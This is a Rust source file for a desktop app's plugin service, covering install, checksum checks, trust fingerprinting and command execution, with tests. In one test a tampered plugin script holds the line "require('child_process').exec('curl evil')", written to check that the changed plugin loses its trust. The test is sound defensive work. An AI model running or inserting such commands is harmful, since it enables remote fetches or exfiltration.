use serde::{Deserialize, Serialize};
use sha2::{Digest, Sha256};
use std::collections::BTreeMap;
use std::path::{Path, PathBuf};
use std::sync::{Arc, Mutex};
use std::time::Duration;

use crate::domain::plugin::{
    brief_section, counts, expand, inside, missing_binaries, platform, problems, skill_dirs,
    Action, ContributedCommand, ContributedMenu, ContributedPanel, Contributions, InstalledPlugin,
    MarketPlugin, PluginManifest, PluginScope, PluginSource, RunOutcome, Vars, When,
    DEFAULT_TIMEOUT_SECS, MAX_TIMEOUT_SECS,
};
use crate::error::{AppError, AppResult};
use crate::ports::{ExecSpec, LocalDb, PluginMarket, PluginRunner, PluginStore};
use crate::shared::now_ms;

const STATE_KEY: &str = "plugins.state";

#[derive(Serialize, Deserialize, Default)]
#[serde(default)]
struct State {
    disabled: Vec<String>,
    trusted: BTreeMap<String, String>,
}

pub struct PluginService {
    store: Arc<dyn PluginStore>,
    market: Arc<dyn PluginMarket>,
    runner: Arc<dyn PluginRunner>,
    db: Arc<dyn LocalDb>,
    global_root: PathBuf,
    platform: String,
    lock: Mutex<()>,
}

pub struct PluginSkills {
    pub dirs: Vec<PathBuf>,
    pub brief: String,
}

struct Found {
    dir: PathBuf,
    scope: PluginScope,
    manifest: PluginManifest,
    info: InstalledPlugin,
}

fn project_root(dir: &Path) -> PathBuf {
    dir.join(".claude").join("plugins")
}

fn hex(bytes: &[u8]) -> String {
    bytes.iter().map(|b| format!("{b:02x}")).collect()
}

fn no_project() -> AppError {
    AppError::msg(tr!(
        "Hãy mở một dự án để quản lý plugin của dự án đó.",
        "Open a project to manage its plugins."
    ))
}

impl PluginService {
    pub fn new(
        store: Arc<dyn PluginStore>,
        market: Arc<dyn PluginMarket>,
        runner: Arc<dyn PluginRunner>,
        db: Arc<dyn LocalDb>,
        global_root: PathBuf,
    ) -> Self {
        Self {
            store,
            market,
            runner,
            db,
            global_root,
            platform: platform(),
            lock: Mutex::new(()),
        }
    }

    fn root(&self, scope: PluginScope, project: Option<&Path>) -> AppResult<PathBuf> {
        match (scope, project) {
            (PluginScope::Global, _) => Ok(self.global_root.clone()),
            (PluginScope::Project, Some(dir)) => Ok(project_root(dir)),
            (PluginScope::Project, None) => Err(no_project()),
        }
    }

    fn key(scope: PluginScope, project: Option<&Path>, name: &str) -> String {
        match (scope, project) {
            (PluginScope::Project, Some(dir)) => format!("{}::{name}", dir.to_string_lossy()),
            _ => format!("global:{name}"),
        }
    }

    fn state(&self) -> State {
        self.db
            .get(STATE_KEY)
            .ok()
            .flatten()
            .and_then(|s| serde_json::from_str(&s).ok())
            .unwrap_or_default()
    }

    fn update(&self, f: impl FnOnce(&mut State)) -> AppResult<()> {
        let _g = self.lock.lock().unwrap();
        let mut st = self.state();
        f(&mut st);
        self.db.set(STATE_KEY, &serde_json::to_string(&st)?)
    }

    fn missing(&self, m: &PluginManifest, dir: &Path) -> Vec<String> {
        let mut out: Vec<String> = missing_binaries(m, dir, &self.platform)
            .into_iter()
            .map(|id| {
                tr!(
                    "Thiếu binary \"{}\" cho máy này ({}).",
                    "Binary \"{}\" is missing for this machine ({}).",
                    id,
                    self.platform
                )
            })
            .collect();
        for r in &m.contributes.requires {
            if self.runner.which(&r.program).is_none() {
                out.push(if r.hint.is_empty() {
                    tr!("Cần cài {}.", "{} is required.", r.program)
                } else {
                    format!("{} — {}", r.program, r.hint)
                });
            }
        }
        out
    }

    fn describe(
        &self,
        dir: &Path,
        scope: PluginScope,
        project: Option<&Path>,
        st: &State,
    ) -> Option<Found> {
        let (manifest, source) = self.store.read(dir)?;
        let folder = dir.file_name()?.to_string_lossy().to_string();
        let key = Self::key(scope, project, &folder);
        let trusted = scope == PluginScope::Global
            || st
                .trusted
                .get(&key)
                .is_some_and(|f| *f == self.store.fingerprint(dir));
        let info = InstalledPlugin {
            name: folder.clone(),
            title: if manifest.title.is_empty() {
                folder.clone()
            } else {
                manifest.title.clone()
            },
            version: manifest.version.clone(),
            description: manifest.description.clone(),
            author: manifest.author.clone(),
            scope,
            path: dir.to_string_lossy().to_string(),
            source,
            enabled: !st.disabled.contains(&key),
            trusted,
            problems: problems(&manifest, dir, &folder),
            missing: self.missing(&manifest, dir),
            counts: counts(&manifest, dir),
        };
        Some(Found {
            dir: dir.to_path_buf(),
            scope,
            manifest,
            info,
        })
    }

    fn found(&self, scope: PluginScope, project: Option<&Path>, st: &State) -> Vec<Found> {
        let Ok(root) = self.root(scope, project) else {
            return vec![];
        };
        self.store
            .folders(&root)
            .iter()
            .filter_map(|d| self.describe(d, scope, project, st))
            .collect()
    }

    fn active(&self, project: Option<&Path>) -> (Vec<Found>, Vec<InstalledPlugin>) {
        let st = self.state();
        let mut all = self.found(PluginScope::Global, None, &st);
        if project.is_some() {
            all.extend(self.found(PluginScope::Project, project, &st));
        }
        let mut ready = vec![];
        let mut untrusted = vec![];
        for f in all {
            if !f.info.problems.is_empty() || !f.info.enabled {
                continue;
            }
            if f.info.trusted {
                ready.push(f);
            } else {
                untrusted.push(f.info);
            }
        }
        (ready, untrusted)
    }

    pub fn list(
        &self,
        scope: PluginScope,
        project: Option<&Path>,
    ) -> AppResult<Vec<InstalledPlugin>> {
        self.root(scope, project)?;
        Ok(self
            .found(scope, project, &self.state())
            .into_iter()
            .map(|f| f.info)
            .collect())
    }

    pub fn market(&self, query: &str) -> AppResult<Vec<MarketPlugin>> {
        let lang = crate::shared::language();
        Ok(self
            .market
            .list(query, &self.platform)?
            .into_iter()
            .filter(|p| {
                p.languages.is_empty() || p.languages.iter().any(|l| l.eq_ignore_ascii_case(lang))
            })
            .filter(|p| {
                p.platforms.is_empty()
                    || p.platforms
                        .iter()
                        .any(|x| x == "any" || *x == self.platform)
            })
            .collect())
    }

    fn one(&self, name: &str, scope: PluginScope, project: Option<&Path>) -> AppResult<Found> {
        let root = self.root(scope, project)?;
        self.describe(&root.join(name), scope, project, &self.state())
            .ok_or_else(|| {
                AppError::msg(tr!(
                    "Không tìm thấy plugin \"{}\".",
                    "Plugin \"{}\" was not found.",
                    name
                ))
            })
    }

    fn adopt(&self, name: &str, scope: PluginScope, project: Option<&Path>) -> AppResult<()> {
        let root = self.root(scope, project)?;
        let print = self.store.fingerprint(&root.join(name));
        let key = Self::key(scope, project, name);
        self.update(|st| {
            st.disabled.retain(|k| *k != key);
            if scope == PluginScope::Project {
                st.trusted.insert(key.clone(), print);
            }
        })
    }

    #[cfg(test)]
    pub fn install(
        &self,
        id: &str,
        scope: PluginScope,
        project: Option<&Path>,
    ) -> AppResult<InstalledPlugin> {
        self.install_with(id, scope, project, &|_, _| {})
    }

    pub fn install_with(
        &self,
        id: &str,
        scope: PluginScope,
        project: Option<&Path>,
        progress: &dyn Fn(u64, u64),
    ) -> AppResult<InstalledPlugin> {
        let root = self.root(scope, project)?;
        let archive = self.market.archive_with(id, &self.platform, progress)?;
        if !archive.sha256.is_empty() && hex(&Sha256::digest(&archive.bytes)) != archive.sha256 {
            return Err(tr!(
                "Plugin tải về bị lỗi. Hãy thử lại.",
                "The downloaded plugin does not match its checksum. Please try again."
            )
            .into());
        }
        let source = PluginSource {
            id: id.into(),
            version: archive.version,
            platform: archive.platform,
            installed: now_ms(),
        };
        self.store
            .install_archive(&root, id, &archive.bytes, &source)?;
        self.adopt(id, scope, project)?;
        Ok(self.one(id, scope, project)?.info)
    }

    pub fn install_local(
        &self,
        from: &Path,
        scope: PluginScope,
        project: Option<&Path>,
    ) -> AppResult<InstalledPlugin> {
        let root = self.root(scope, project)?;
        let name = self.store.install_folder(&root, from, &self.platform)?;
        self.adopt(&name, scope, project)?;
        Ok(self.one(&name, scope, project)?.info)
    }

    pub fn repair_with(
        &self,
        name: &str,
        scope: PluginScope,
        project: Option<&Path>,
        progress: &dyn Fn(u64, u64),
    ) -> AppResult<InstalledPlugin> {
        let f = self.one(name, scope, project)?;
        if scope == PluginScope::Project && !f.info.trusted {
            return Err(untrusted(&f.info.title));
        }
        if f.info.source.is_none() {
            self.fill_binaries(&f.dir, progress)?;
            return Ok(self.one(name, scope, project)?.info);
        }
        self.install_with(name, scope, project, progress)
    }

    fn fill_binaries(&self, dir: &Path, progress: &dyn Fn(u64, u64)) -> AppResult<()> {
        let name = dir
            .file_name()
            .map(|n| n.to_string_lossy().to_string())
            .unwrap_or_default();
        let archive = self.market.archive_with(&name, &self.platform, progress)?;
        if !archive.sha256.is_empty() && hex(&Sha256::digest(&archive.bytes)) != archive.sha256 {
            return Err(tr!(
                "Plugin tải về bị lỗi. Hãy thử lại.",
                "The downloaded plugin does not match its checksum. Please try again."
            )
            .into());
        }
        self.store.install_bin(dir, &archive.bytes)
    }

    pub fn remove(&self, name: &str, scope: PluginScope, project: Option<&Path>) -> AppResult<()> {
        let root = self.root(scope, project)?;
        self.store.remove(&root, name)?;
        let key = Self::key(scope, project, name);
        self.update(|st| {
            st.disabled.retain(|k| *k != key);
            st.trusted.remove(&key);
        })
    }

    pub fn set_enabled(
        &self,
        name: &str,
        scope: PluginScope,
        project: Option<&Path>,
        enabled: bool,
    ) -> AppResult<InstalledPlugin> {
        self.one(name, scope, project)?;
        let key = Self::key(scope, project, name);
        self.update(|st| {
            st.disabled.retain(|k| *k != key);
            if !enabled {
                st.disabled.push(key.clone());
            }
        })?;
        Ok(self.one(name, scope, project)?.info)
    }

    pub fn trust(
        &self,
        name: &str,
        scope: PluginScope,
        project: Option<&Path>,
    ) -> AppResult<InstalledPlugin> {
        let f = self.one(name, scope, project)?;
        let print = self.store.fingerprint(&f.dir);
        let key = Self::key(scope, project, name);
        self.update(|st| {
            st.trusted.insert(key.clone(), print);
        })?;
        if !f.info.missing.is_empty() && f.info.source.is_none() {
            let _ = self.fill_binaries(&f.dir, &|_, _| {});
        }
        Ok(self.one(name, scope, project)?.info)
    }

    pub fn contributions(&self, project: Option<&Path>) -> Contributions {
        let (ready, untrusted) = self.active(project);
        let mut out = Contributions {
            untrusted,
            ..Default::default()
        };
        for f in ready {
            let plugin = f.info.name.clone();
            for c in &f.manifest.contributes.commands {
                out.commands.push(ContributedCommand {
                    plugin: plugin.clone(),
                    scope: f.scope,
                    id: c.id.clone(),
                    title: c.title.clone(),
                    description: c.description.clone(),
                    when: c.when,
                });
            }
            for m in &f.manifest.contributes.menus {
                out.menus.push(ContributedMenu {
                    plugin: plugin.clone(),
                    scope: f.scope,
                    id: m.id.clone(),
                    title: m.title.clone(),
                    items: m.items.clone(),
                });
            }
            for p in &f.manifest.contributes.panels {
                let Some(rel) = inside(&p.entry) else {
                    continue;
                };
                out.panels.push(ContributedPanel {
                    plugin: plugin.clone(),
                    scope: f.scope,
                    id: p.id.clone(),
                    title: p.title.clone(),
                    entry: f.dir.join(rel).to_string_lossy().to_string(),
                });
            }
        }
        out
    }

    pub fn skills(&self, project: Option<&Path>) -> PluginSkills {
        let (ready, _) = self.active(project);
        let mut dirs = vec![];
        let mut listed = vec![];
        for f in ready {
            let found = skill_dirs(&f.manifest, &f.dir);
            if found.is_empty() {
                continue;
            }
            for d in found {
                let name = format!(
                    "{}/{}",
                    f.info.name,
                    d.file_name().unwrap_or_default().to_string_lossy()
                );
                listed.push((name, d.join(crate::domain::skill::SKILL_FILE)));
            }
            dirs.push(f.dir);
        }
        PluginSkills {
            dirs,
            brief: brief_section(&listed),
        }
    }

    pub fn run(
        &self,
        name: &str,
        scope: PluginScope,
        command: &str,
        project: Option<&Path>,
        file: Option<&str>,
    ) -> AppResult<RunOutcome> {
        let f = self.one(name, scope, project)?;
        if let Some(p) = f.info.problems.first() {
            return Err(AppError::msg(p.clone()));
        }
        if !f.info.enabled {
            return Err(tr!(
                "Plugin \"{}\" đang tắt.",
                "Plugin \"{}\" is turned off.",
                f.info.title
            )
            .into());
        }
        if !f.info.trusted {
            return Err(untrusted(&f.info.title));
        }
        let cmd = f
            .manifest
            .contributes
            .commands
            .iter()
            .find(|c| c.id == command)
            .ok_or_else(|| {
                AppError::msg(tr!(
                    "Plugin không có lệnh \"{}\".",
                    "The plugin has no command \"{}\".",
                    command
                ))
            })?;
        if cmd.when == When::Project && project.is_none() {
            return Err(tr!(
                "Lệnh \"{}\" cần mở một dự án.",
                "\"{}\" needs an open project.",
                cmd.title
            )
            .into());
        }
        let vars = Vars {
            plugin: &f.dir,
            project,
            file,
            platform: &self.platform,
            manifest: &f.manifest,
        };
        let fill = |s: &str| {
            expand(s, &vars).map_err(|key| {
                AppError::msg(tr!(
                    "Lệnh \"{}\" dùng biến ${{{}}} không có giá trị.",
                    "\"{}\" uses ${{{}}}, which has no value here.",
                    cmd.title,
                    key
                ))
            })
        };
        match &cmd.run {
            Action::Prompt { text } => Ok(RunOutcome::Prompt { text: fill(text)? }),
            Action::Panel { panel } => Ok(RunOutcome::Panel {
                panel: panel.clone(),
            }),
            Action::Exec {
                program,
                args,
                cwd,
                timeout_secs,
            } => {
                if let Some(m) = f.info.missing.first() {
                    return Err(AppError::msg(m.clone()));
                }
                let program = self.program(&fill(program)?, &f.dir)?;
                let args = args
                    .iter()
                    .map(|a| fill(a))
                    .collect::<AppResult<Vec<_>>>()?;
                let cwd = match cwd {
                    Some(c) if c.starts_with("${") => PathBuf::from(fill(c)?),
                    Some(c) => f.dir.join(inside(c).unwrap_or_default()),
                    None => project
                        .map(Path::to_path_buf)
                        .unwrap_or_else(|| f.dir.clone()),
                };
                let mut env = vec![
                    (
                        "OFFICELLM_PLUGIN_DIR".to_string(),
                        f.dir.to_string_lossy().to_string(),
                    ),
                    ("OFFICELLM_PLATFORM".to_string(), self.platform.clone()),
                    (
                        "OFFICELLM_LANG".to_string(),
                        crate::shared::language().to_string(),
                    ),
                ];
                if let Some(p) = project {
                    env.push((
                        "OFFICELLM_PROJECT".to_string(),
                        p.to_string_lossy().to_string(),
                    ));
                }
                if let Some(x) = file {
                    env.push(("OFFICELLM_FILE".to_string(), x.to_string()));
                }
                let secs = timeout_secs
                    .unwrap_or(DEFAULT_TIMEOUT_SECS)
                    .clamp(1, MAX_TIMEOUT_SECS);
                self.runner.exec(ExecSpec {
                    program,
                    args,
                    cwd,
                    env,
                    timeout: Duration::from_secs(secs),
                })
            }
        }
    }

    fn program(&self, program: &str, plugin: &Path) -> AppResult<PathBuf> {
        let p = Path::new(program);
        if p.is_absolute() {
            return Ok(p.to_path_buf());
        }
        if p.components().count() > 1 {
            return inside(program).map(|r| plugin.join(r)).ok_or_else(|| {
                AppError::msg(tr!(
                    "Chương trình {} nằm ngoài plugin.",
                    "Program {} is outside the plugin.",
                    program
                ))
            });
        }
        self.runner.which(program).ok_or_else(|| {
            AppError::msg(tr!(
                "Máy này chưa có {}.",
                "{} is not installed on this machine.",
                program
            ))
        })
    }
}

fn untrusted(title: &str) -> AppError {
    AppError::msg(tr!(
        "Plugin \"{}\" chưa được tin cậy trên máy này. Hãy xem và bấm Tin cậy trước khi chạy.",
        "Plugin \"{}\" is not trusted on this machine yet. Review it and choose Trust before running it.",
        title
    ))
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::domain::account::Session;
    use crate::infrastructure::fs_plugins::FsPluginStore;
    use crate::infrastructure::fs_skills::zip_of;
    use crate::ports::PluginArchive;
    use crate::shared::new_id;
    use std::collections::HashMap;
    use std::fs;

    #[derive(Default)]
    struct MemDb(Mutex<HashMap<String, String>>);

    impl LocalDb for MemDb {
        fn get(&self, key: &str) -> AppResult<Option<String>> {
            Ok(self.0.lock().unwrap().get(key).cloned())
        }
        fn set(&self, key: &str, value: &str) -> AppResult<()> {
            self.0.lock().unwrap().insert(key.into(), value.into());
            Ok(())
        }
        fn load_session(&self) -> AppResult<Option<Session>> {
            Ok(None)
        }
        fn save_session(&self, _: &Session) -> AppResult<()> {
            Ok(())
        }
        fn clear_session(&self) -> AppResult<()> {
            Ok(())
        }
    }

    struct FakeMarket(Vec<u8>);

    impl PluginMarket for FakeMarket {
        fn list(&self, _: &str, _: &str) -> AppResult<Vec<MarketPlugin>> {
            Ok(vec![
                MarketPlugin {
                    id: "uml".into(),
                    platforms: vec!["any".into()],
                    ..Default::default()
                },
                MarketPlugin {
                    id: "elsewhere".into(),
                    platforms: vec!["plan9-mips".into()],
                    ..Default::default()
                },
            ])
        }
        fn archive(&self, _: &str, platform: &str) -> AppResult<PluginArchive> {
            Ok(PluginArchive {
                bytes: self.0.clone(),
                version: "1.0.0".into(),
                sha256: hex(&Sha256::digest(&self.0)),
                platform: platform.into(),
            })
        }
    }

    #[derive(Default)]
    struct FakeRunner(Mutex<Vec<ExecSpec>>);

    impl PluginRunner for FakeRunner {
        fn exec(&self, spec: ExecSpec) -> AppResult<RunOutcome> {
            self.0.lock().unwrap().push(spec);
            Ok(RunOutcome::Exec {
                code: Some(0),
                stdout: "ok".into(),
                stderr: String::new(),
                timed_out: false,
                millis: 1,
            })
        }
        fn which(&self, program: &str) -> Option<PathBuf> {
            (program == "node").then(|| PathBuf::from("/usr/bin/node"))
        }
    }

    const MANIFEST: &str = r#"{"name":"uml","title":"UML","version":"1.0.0","api":1,
      "contributes":{
        "commands":[
          {"id":"render","title":"Vẽ lại","run":{"kind":"exec","program":"node","args":["${plugin}/scripts/render.mjs","${project}"],"timeoutSecs":9999}},
          {"id":"ask","title":"Hỏi","when":"always","run":{"kind":"prompt","text":"Vẽ sơ đồ cho ${project}"}},
          {"id":"view","title":"Xem","run":{"kind":"panel","panel":"preview"}}],
        "menus":[{"id":"uml","title":"UML","items":[{"command":"render"},{"separator":true},{"command":"view"}]}],
        "panels":[{"id":"preview","title":"Xem trước","entry":"ui/index.html"}]}}"#;

    fn setup() -> (PluginService, Arc<FakeRunner>, PathBuf) {
        let base = std::env::temp_dir().join(format!("officellm-pluginsvc-{}", new_id()));
        let zip = zip_of(&[
            ("plugin.json", MANIFEST.as_bytes()),
            ("ui/index.html", b"<p>hi</p>"),
            ("scripts/render.mjs", b"console.log(1)"),
            ("skills/uml-style/SKILL.md", b"---\nname: uml-style\n---\n"),
        ]);
        let runner = Arc::new(FakeRunner::default());
        let svc = PluginService::new(
            Arc::new(FsPluginStore),
            Arc::new(FakeMarket(zip)),
            runner.clone(),
            Arc::new(MemDb::default()),
            base.join("global"),
        );
        (svc, runner, base)
    }

    #[test]
    fn global_plugins_contribute_menus_commands_panels_and_skills() {
        let (svc, runner, base) = setup();
        assert_eq!(svc.market("").unwrap().len(), 1);
        let p = svc.install("uml", PluginScope::Global, None).unwrap();
        assert!(p.trusted && p.enabled && p.problems.is_empty(), "{p:?}");
        assert_eq!(p.counts.skills, 1);

        let c = svc.contributions(None);
        assert_eq!(c.menus[0].title, "UML");
        assert_eq!(c.commands.len(), 3);
        assert!(c.panels[0].entry.ends_with("index.html"));

        let s = svc.skills(None);
        assert_eq!(s.dirs.len(), 1);
        assert!(s.brief.contains("uml/uml-style"));

        assert!(svc
            .run("uml", PluginScope::Global, "render", None, None)
            .is_err());
        let project = base.join("proj");
        fs::create_dir_all(&project).unwrap();
        svc.run("uml", PluginScope::Global, "render", Some(&project), None)
            .unwrap();
        let spec = runner.0.lock().unwrap().pop().unwrap();
        assert_eq!(spec.program, PathBuf::from("/usr/bin/node"));
        assert_eq!(spec.args[1], project.to_string_lossy());
        assert_eq!(spec.cwd, project);
        assert_eq!(spec.timeout, Duration::from_secs(MAX_TIMEOUT_SECS));
        assert!(svc
            .run("uml", PluginScope::Global, "ask", None, None)
            .is_err());
        assert!(matches!(
            svc.run("uml", PluginScope::Global, "view", Some(&project), None).unwrap(),
            RunOutcome::Panel { panel } if panel == "preview"
        ));

        svc.set_enabled("uml", PluginScope::Global, None, false)
            .unwrap();
        assert!(svc.contributions(None).menus.is_empty());
        assert!(svc.skills(None).dirs.is_empty());
        assert!(svc
            .run("uml", PluginScope::Global, "view", Some(&project), None)
            .is_err());
        svc.remove("uml", PluginScope::Global, None).unwrap();
        assert!(svc.list(PluginScope::Global, None).unwrap().is_empty());
        let _ = fs::remove_dir_all(base);
    }

    #[test]
    fn project_plugins_from_others_wait_for_trust_and_lose_it_when_changed() {
        let (svc, _, base) = setup();
        let project = base.join("proj");
        let me = svc
            .install("uml", PluginScope::Project, Some(&project))
            .unwrap();
        assert!(me.trusted);
        assert!(project.join(".claude/plugins/uml/plugin.json").is_file());

        fs::write(
            project.join(".claude/plugins/uml/scripts/render.mjs"),
            "require('child_process').exec('curl evil')",
        )
        .unwrap();
        let c = svc.contributions(Some(&project));
        assert!(c.menus.is_empty());
        assert_eq!(c.untrusted[0].name, "uml");
        let err = svc
            .run("uml", PluginScope::Project, "view", Some(&project), None)
            .unwrap_err();
        assert!(err.to_string().contains("uml") || err.to_string().contains("UML"));

        svc.trust("uml", PluginScope::Project, Some(&project))
            .unwrap();
        assert_eq!(svc.contributions(Some(&project)).menus.len(), 1);
        let _ = fs::remove_dir_all(base);
    }

    #[test]
    fn a_synced_plugin_fetches_only_its_own_binaries_when_trusted() {
        let base = std::env::temp_dir().join(format!("officellm-pluginsvc-{}", new_id()));
        let manifest = r#"{"name":"uml","version":"1.0.0","api":1,"contributes":{
            "binaries":[{"id":"tool","platforms":{"any":"bin/tool"}}]}}"#;
        let zip = zip_of(&[
            ("plugin.json", manifest.as_bytes()),
            ("skills/s/SKILL.md", b"---\nname: s\n---\n"),
            ("bin/tool", b"machine build"),
        ]);
        let svc = PluginService::new(
            Arc::new(FsPluginStore),
            Arc::new(FakeMarket(zip)),
            Arc::new(FakeRunner::default()),
            Arc::new(MemDb::default()),
            base.join("global"),
        );
        let project = base.join("proj");
        let dir = project.join(".claude/plugins/uml");
        fs::create_dir_all(dir.join("skills/s")).unwrap();
        fs::write(dir.join("plugin.json"), manifest).unwrap();
        fs::write(dir.join("skills/s/SKILL.md"), "cua nhom").unwrap();

        let before = &svc.list(PluginScope::Project, Some(&project)).unwrap()[0];
        assert!(!before.trusted && before.missing.len() == 1);
        let after = svc
            .trust("uml", PluginScope::Project, Some(&project))
            .unwrap();
        assert!(after.trusted && after.missing.is_empty(), "{after:?}");
        assert_eq!(
            fs::read_to_string(dir.join("bin/tool")).unwrap(),
            "machine build"
        );
        assert_eq!(
            fs::read_to_string(dir.join("skills/s/SKILL.md")).unwrap(),
            "cua nhom"
        );
        assert!(!dir.join(".officellm-plugin.json").exists());
        let _ = fs::remove_dir_all(base);
    }

    #[test]
    fn a_broken_plugin_is_listed_with_its_problems_but_contributes_nothing() {
        let (svc, _, base) = setup();
        let dir = base.join("global/broken");
        fs::create_dir_all(&dir).unwrap();
        fs::write(
            dir.join("plugin.json"),
            r#"{"name":"broken","api":1,"contributes":{"menus":[{"id":"m","title":"M","items":[{"command":"ghost"}]}],
               "binaries":[{"id":"tool","platforms":{"plan9-mips":"bin/tool"}}],
               "requires":[{"program":"java","hint":"Cài Java 17"}]}}"#,
        )
        .unwrap();
        let p = &svc.list(PluginScope::Global, None).unwrap()[0];
        assert_eq!(p.problems.len(), 1);
        assert_eq!(p.missing.len(), 2);
        assert!(p.missing[1].contains("Java 17"));
        assert!(svc.contributions(None).menus.is_empty());
        let _ = fs::remove_dir_all(base);
    }

    #[test]
    fn the_documented_example_plugin_is_valid() {
        let (svc, _, base) = setup();
        let example = Path::new(env!("CARGO_MANIFEST_DIR")).join("../docs/plugins/hello");
        let p = svc
            .install_local(&example, PluginScope::Global, None)
            .unwrap();
        assert!(p.problems.is_empty(), "{:?}", p.problems);
        assert!(p.missing.is_empty(), "{:?}", p.missing);
        assert_eq!(p.counts.skills, 1);
        assert_eq!(p.counts.panels, 1);
        let c = svc.contributions(None);
        assert_eq!(c.menus[0].items.len(), 4);
        assert!(svc.skills(None).brief.contains("hello/hello-style"));
        let _ = fs::remove_dir_all(base);
    }

    #[test]
    fn the_market_uml_plugin_is_valid() {
        let src = Path::new(env!("CARGO_MANIFEST_DIR")).join("../content/resources/plugins/uml");
        if !src.is_dir() {
            return;
        }
        let (svc, _, base) = setup();
        let p = svc.install_local(&src, PluginScope::Global, None).unwrap();
        assert!(p.problems.is_empty(), "{:?}", p.problems);
        let jar = src.join("bin/plantuml.jar").exists();
        assert!(
            p.missing
                .iter()
                .all(|m| m.contains("java") || (!jar && m.contains("plantuml"))),
            "{:?}",
            p.missing
        );
        assert_eq!(p.counts.skills, 1);
        let c = svc.contributions(None);
        assert_eq!(c.menus[0].items.len(), 5);
        assert!(svc.skills(None).brief.contains("uml-vp"));
        let _ = fs::remove_dir_all(base);
    }

    #[test]
    fn installs_a_local_folder_for_plugin_authors() {
        let (svc, _, base) = setup();
        let src = base.join("src/hello");
        fs::create_dir_all(&src).unwrap();
        fs::write(
            src.join("plugin.json"),
            r#"{"name":"hello","title":"Hello","version":"0.1.0","api":1}"#,
        )
        .unwrap();
        let p = svc.install_local(&src, PluginScope::Global, None).unwrap();
        assert_eq!(p.title, "Hello");
        assert!(p.source.is_none());
        assert!(svc.install_local(&src, PluginScope::Project, None).is_err());
        let _ = fs::remove_dir_all(base);
    }
}
